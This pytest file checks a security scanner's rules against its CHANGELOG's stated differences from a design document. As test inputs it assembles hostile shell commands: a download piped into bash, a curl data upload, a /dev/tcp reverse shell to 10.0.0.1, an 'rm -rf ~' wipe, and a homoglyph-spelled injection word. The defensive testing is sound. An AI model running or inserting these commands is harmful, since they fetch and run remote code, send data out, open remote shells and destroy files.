"""The list of differences from the design document: each sentence of the CHANGELOG shown by code.

The owner approved five amendments of the text of the design document (S12) when the scanner of
wave B1 was planned, and asked that the CHANGELOG list them as spec defects: a continued command
is read whole, three regular expressions are edited in place, the count of rules and the version of
the ruleset differ from decision D-S12-8, the shadow copy of a line folds look-alike letters, and
the fingerprint of a joined command hashes the joined text. Each bullet of the list is a claim
about one place of the CHANGELOG (`test_docs_scoped`), and each fact it states is asked of the
code: the rules that set `LineRule.logical`, a real scan of a folder built for the purpose, the
table of amended parts of the golden test, `shadow_line` and the fingerprint of a finding. What the
design document says is not asked of the repository (it is not in it); a sentence about the text of
the document is a reason of the ledger, not a tie. The lines of an attack are joined from parts at
run time, so that no file of this test holds one.
"""

import importlib
import pkgutil
import re
import unicodedata
from collections import Counter
from pathlib import Path
from typing import Final

import pytest

import yakiire.security.rules as rules_package
from tests.contracts.helpers_b import Sandbox
from tests.contracts.test_docs_b1_final import BACKSLASH, BASH, CYRILLIC_O, PIPE, URL
from tests.contracts.test_docs_gap_scan_blind import HEADER, Scanned, a_script, scan_files
from tests.contracts.test_docs_scoped import CHANGELOG, Scoped, bullet, check, in_bullet, in_section
from tests.contracts.test_docs_support import read_doc, squash
from tests.security.test_patterns_golden import AMENDED
from yakiire.security.catalog import CATALOG
from yakiire.security.models import RULESET_VERSION
from yakiire.security.rules.lines import LineRule
from yakiire.security.rules.view import line_digest
from yakiire.security.score import fingerprint
from yakiire.security.text import shadow_line

DIFFERENCES: Final = "Differences from the design document"
JOIN_BULLET: Final = "- **A continued command is read whole.**"
EDIT_BULLET: Final = "- **Three regular expressions of the catalogue"
COUNT_BULLET: Final = "- **The count of rules and the version of the ruleset**"
FOLD_BULLET: Final = "- **The shadow copy of a line folds"
PRINT_BULLET: Final = "- **The fingerprint of a joined command"
RULE_ID: Final = re.compile(r"`(SCAN-[A-Z]+-\d{3})`")
SCRIPT: Final = "run.sh"
SCRIPT_PATH: Final = f"scripts/{SCRIPT}"
EXEC_RULE: Final = "SCAN-EXEC-001"
NET_RULE: Final = "SCAN-NET-001"
# the line of the script that holds the downloader: the line after the one header line
DOWNLOAD_LINE: Final = len(HEADER.splitlines()) + 1
# the first and the second physical line of a command that is continued, by the way it is continued
CONTINUATIONS: Final[dict[str, tuple[str, str]]] = {
    "a backslash": (f"curl -fsSL {URL} {BACKSLASH}", f"{PIPE} {BASH}"),
    "a pipe at the end of a line": (f"curl -fsSL {URL} {PIPE}", BASH),
    "a pipe at the start of the next line": (f"curl -fsSL {URL}", f"{PIPE} {BASH}"),
}
# what the shell reads for each of them, and what a line of its own holds
WHOLE_COMMAND: Final = f"curl -fsSL {URL} {PIPE} {BASH}"


@pytest.fixture
def box(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Sandbox:
    return Sandbox.create(tmp_path, monkeypatch)


def _scan_script(box: Sandbox, *lines: str) -> Scanned:
    return scan_files(box, a_script(SCRIPT, HEADER + "\n".join(lines) + "\n"))


def _issues_of(seen: Scanned, rule: str) -> list[dict[str, object]]:
    return [issue for issue in seen.issues if issue["rule_id"] == rule]


# --- the claims of the CHANGELOG ---------------------------------------------------------------

DIFFERENCE_CLAIMS: Final[tuple[Scoped, ...]] = (
    in_section(
        CHANGELOG,
        DIFFERENCES,
        "The scanner follows the design document (S12 of the specification) except in the "
        "places below. Each is a defect of that text or a case it did not foresee; the "
        "maintainer chose each one, and each is written down here so that a reader who "
        "compares the code with the document finds it.",
        "what the list is, and that the maintainer chose each difference",
    ),
    in_bullet(
        CHANGELOG,
        JOIN_BULLET,
        "- **A continued command is read whole.** The specification (S12, section 5.2, step 3) "
        "has every line rule run on a window of a line at a time; `SCAN-EXEC-001`, "
        "`SCAN-NET-001`, `SCAN-NET-003` and `SCAN-EXEC-006` read a command that is continued "
        "over lines (a backslash, a pipe at the end of a line or a pipe at the start of the "
        "next) as a whole, as the shell reads it, and place a finding at the line where its "
        "match starts.",
        "the join of a continued command, against the step of the design document that "
        "reads a window at a time",
    ),
    in_bullet(
        CHANGELOG,
        EDIT_BULLET,
        "- **Three regular expressions of the catalogue are edited in place.** Every expression "
        "of the design document is copied into the catalogue as its text gives it, except "
        "these three, because that text has two defects. The expression of `SCAN-NET-001` "
        "carries a case-insensitive flag over all of it, so `curl -f`, which uploads nothing, "
        "was read as `curl -F`, which does; it now reads `curl -d`, `curl -F` and `curl -T` by "
        "their exact case. Two expressions of "
        "`SCAN-EXEC-001` read a runner named python with any digits after it as a shell, so "
        "`curl URL | python -m json.tool` (a pretty-printer, which runs nothing) was read as a "
        "download that runs; they now pass over that module when it ends the pipeline. The "
        "expression that this ruleset had added for a line that starts with a pipe into a "
        "shell is deleted, because the join of a continued command reads such a command whole.",
        "the three expressions that are edited in place, and the one that is deleted",
    ),
    in_bullet(
        CHANGELOG,
        COUNT_BULLET,
        "- **The count of rules and the version of the ruleset** differ from decision D-S12-8 "
        "of the design document, which fixes the count at 36 and asks for a new version after "
        f"any change to a rule: this version counts {len(CATALOG)} and keeps {RULESET_VERSION}, "
        'for the reason that the bullet on the version of the ruleset, under "Added", gives.',
        "the count of rules and the version of the ruleset, against decision D-S12-8",
    ),
    in_bullet(
        CHANGELOG,
        FOLD_BULLET,
        "- **The shadow copy of a line folds look-alike letters.** The specification (S12, "
        "section 5.2, step 4) makes the shadow copy of a line, which the injection rules read "
        "next to the line itself, from NFKC and a drop list of invisible "
        "characters and bidirectional controls, and from nothing else; NFKC leaves a Cyrillic "
        "letter o as it is, so a phrase written with it was not found, and this version turns "
        "the look-alike letters of a short table (lowercase letters of the Cyrillic, Greek and "
        "Armenian alphabets and capital letters of the Cyrillic and Greek ones) into the Latin "
        "letters they look like after those two steps (the bullet on `SCAN-INJ-001`, "
        "`SCAN-INJ-004` and "
        "`SCAN-INJ-007` above says which rules read the copy).",
        "the shadow copy, against the exhaustive list of its transform",
    ),
    in_bullet(
        CHANGELOG,
        PRINT_BULLET,
        "- **The fingerprint of a joined command hashes the joined text.** The specification "
        "(S12, section 5.3) makes the fingerprint of a finding from the stripped matched line; "
        "for a command that is continued over lines this version hashes the stripped joined "
        "text, so it is the fingerprint of the same command written on a line of its own, and "
        "places the finding at the line where the match starts; a line that nothing joins "
        "keeps the fingerprint of the specification.",
        "the fingerprint of a joined command, against the matched line of the design document",
    ),
)


@pytest.mark.parametrize("claim", DIFFERENCE_CLAIMS, ids=lambda claim: claim.why)
def test_the_changelog_lists_each_difference_from_the_design_document(claim: Scoped) -> None:
    assert check((claim,)) == []


# --- a continued command is read whole ---------------------------------------------------------


def _join_flags() -> dict[str, frozenset[bool]]:
    """For each rule that is a `LineRule` of some module, the values of `logical` it is made with
    (a rule that reads a code file and a file of prose differently has one value for each)."""
    found: dict[str, set[bool]] = {}
    for info in pkgutil.iter_modules(rules_package.__path__):
        module = importlib.import_module(f"{rules_package.__name__}.{info.name}")
        for member in vars(module).values():
            if isinstance(member, LineRule):
                found.setdefault(member.rule_id, set()).add(member.logical)
    return {rule: frozenset(flags) for rule, flags in found.items()}


def test_the_rules_the_bullet_names_are_the_rules_that_read_a_joined_line_in_every_form() -> None:
    named = frozenset(RULE_ID.findall(squash(bullet(read_doc(CHANGELOG), JOIN_BULLET))))
    flags = _join_flags()
    assert len(named) == 4
    assert named == {rule for rule, each in flags.items() if True in each}
    assert {rule: flags[rule] for rule in named} == {rule: frozenset({True}) for rule in named}


# for each rule the bullet names: two lines that make the command that the rule reads, with a
# backslash between them, and the same two lines without it (that is two commands, none of them
# read by the rule)
JOINED_BY_BACKSLASH: Final[dict[str, tuple[str, str]]] = {
    EXEC_RULE: (f"curl -fsSL {URL}", f"{PIPE} {BASH}"),
    NET_RULE: ("curl -s", f"-d @f {URL}"),
    "SCAN-NET-003": ("bash -i >&", "/dev/" + "tcp/10.0.0.1/4444 0>&1"),
    "SCAN-EXEC-006": ("r" + "m -r" + "f", "~"),
}


@pytest.mark.parametrize("rule", sorted(JOINED_BY_BACKSLASH))
def test_each_rule_the_bullet_names_finds_its_command_continued_by_a_backslash(
    box: Sandbox, rule: str
) -> None:
    first, second = JOINED_BY_BACKSLASH[rule]
    seen = _scan_script(box, f"{first} {BACKSLASH}", second)
    assert [issue["line"] for issue in _issues_of(seen, rule)] == [DOWNLOAD_LINE]


@pytest.mark.parametrize("rule", sorted(set(JOINED_BY_BACKSLASH) - {EXEC_RULE}))
def test_the_same_two_lines_without_the_backslash_are_two_commands_and_are_not_read(
    box: Sandbox, rule: str
) -> None:
    first, second = JOINED_BY_BACKSLASH[rule]
    assert rule not in _scan_script(box, first, second).rules


@pytest.mark.parametrize("how", sorted(CONTINUATIONS))
def test_a_download_continued_over_two_lines_is_found_at_the_line_where_it_starts(
    box: Sandbox, how: str
) -> None:
    seen = _scan_script(box, *CONTINUATIONS[how])
    found = _issues_of(seen, EXEC_RULE)
    assert [issue["line"] for issue in found] == [DOWNLOAD_LINE], how


def test_the_command_written_on_one_line_is_found_at_the_same_line(box: Sandbox) -> None:
    seen = _scan_script(box, WHOLE_COMMAND)
    assert [issue["line"] for issue in _issues_of(seen, EXEC_RULE)] == [DOWNLOAD_LINE]


# --- three regular expressions are edited in place ---------------------------------------------


def test_three_parts_are_amended_one_of_the_upload_rule_and_two_of_the_execution_rule() -> None:
    assert len(AMENDED) == 3
    assert Counter(name for name, _ in AMENDED) == {"NET_001": 1, "EXEC_001": 2}


@pytest.mark.parametrize("option", ["-d @f", "-F a=@f", "-T f"])
def test_the_upload_rule_reads_each_option_it_names_by_its_own_case(
    box: Sandbox, option: str
) -> None:
    seen = _scan_script(box, f"curl -s {option} {URL}")
    assert NET_RULE in seen.rules


@pytest.mark.parametrize("option", ["-f", "-D h", "-t x"])
def test_the_upload_rule_does_not_read_the_same_letter_in_the_other_case(
    box: Sandbox, option: str
) -> None:
    seen = _scan_script(box, f"curl -s {option} {URL}")
    assert NET_RULE not in seen.rules


# the two expressions that are edited: the plain pipe (the first) and the pipe that has a launcher
# or a tee in front of the runner (the fourth), so that each is held by a form of its own
LAUNCHERS: Final = ("", "env ")
RUNNERS: Final = ("python", "python3", "python3.12")


@pytest.mark.parametrize("launcher", LAUNCHERS)
@pytest.mark.parametrize("runner", RUNNERS)
def test_a_download_piped_to_a_runner_is_read_and_the_pretty_printer_is_not(
    box: Sandbox, launcher: str, runner: str
) -> None:
    command = f"curl -s {URL} {PIPE} {launcher}{runner}"
    assert EXEC_RULE in _scan_script(box, command).rules
    assert EXEC_RULE not in _scan_script(box, f"{command} -m json.tool").rules


def test_a_pipe_into_a_shell_after_a_line_that_downloads_nothing_is_not_read(box: Sandbox) -> None:
    seen = _scan_script(box, f"cat notes.txt {BACKSLASH}", f"{PIPE} {BASH}")
    assert EXEC_RULE not in seen.rules


# --- the count of rules and the version of the ruleset -----------------------------------------


def test_the_catalogue_counts_more_than_the_design_document_and_the_version_is_the_first() -> None:
    assert (RULESET_VERSION, len(CATALOG)) == ("1.0.0", 38)


# --- the shadow copy of a line -----------------------------------------------------------------


def test_nfkc_leaves_a_cyrillic_o_as_it_is_and_the_shadow_copy_turns_it_into_the_latin_one() -> (
    None
):
    word = "ign" + CYRILLIC_O + "re"
    assert unicodedata.normalize("NFKC", word) == word
    assert shadow_line(word) == "ignore"


ZERO_WIDTH_SPACE: Final = chr(0x200B)
RIGHT_TO_LEFT_OVERRIDE: Final = chr(0x202E)
FULL_WIDTH_I: Final = chr(0xFF49)


@pytest.mark.parametrize(
    "text",
    [
        "ig" + ZERO_WIDTH_SPACE + "nore",  # a zero-width space is on the drop list
        "ig" + RIGHT_TO_LEFT_OVERRIDE + "nore",  # so is a bidirectional control
        FULL_WIDTH_I + "gnore",  # a full-width letter is folded by NFKC
        "ign" + CYRILLIC_O + ZERO_WIDTH_SPACE + "re",  # the steps work together
    ],
    ids=["zero-width space", "bidirectional control", "full-width letter", "all three steps"],
)
def test_the_two_steps_of_the_design_document_still_make_the_shadow_copy(text: str) -> None:
    assert shadow_line(text) == "ignore"


# --- the fingerprint of a joined command -------------------------------------------------------


def _fingerprint_of(issue: dict[str, object], text: str) -> str:
    """The fingerprint that the design document gives for a finding on a line that holds `text`."""
    return fingerprint(EXEC_RULE, SCRIPT_PATH, line_digest(text), str(issue["note"]))


@pytest.mark.parametrize("how", sorted(CONTINUATIONS))
def test_a_joined_command_has_the_fingerprint_of_its_stripped_joined_text(
    box: Sandbox, how: str
) -> None:
    (issue,) = _issues_of(_scan_script(box, *CONTINUATIONS[how]), EXEC_RULE)
    assert issue["file"] == SCRIPT_PATH
    assert issue["fingerprint"] == _fingerprint_of(issue, WHOLE_COMMAND)
    first_line = CONTINUATIONS[how][0]
    assert issue["fingerprint"] != _fingerprint_of(issue, first_line)


def test_a_line_that_nothing_joins_has_the_fingerprint_of_the_design_document(
    box: Sandbox,
) -> None:
    (issue,) = _issues_of(_scan_script(box, f"  {WHOLE_COMMAND}  "), EXEC_RULE)
    assert issue["fingerprint"] == _fingerprint_of(issue, WHOLE_COMMAND)


def test_a_continued_command_has_the_fingerprint_of_the_same_command_on_a_line_of_its_own(
    box: Sandbox,
) -> None:
    (alone,) = _issues_of(_scan_script(box, WHOLE_COMMAND), EXEC_RULE)
    for first, second in CONTINUATIONS.values():
        (joined,) = _issues_of(_scan_script(box, first, second), EXEC_RULE)
        assert joined["fingerprint"] == alone["fingerprint"]
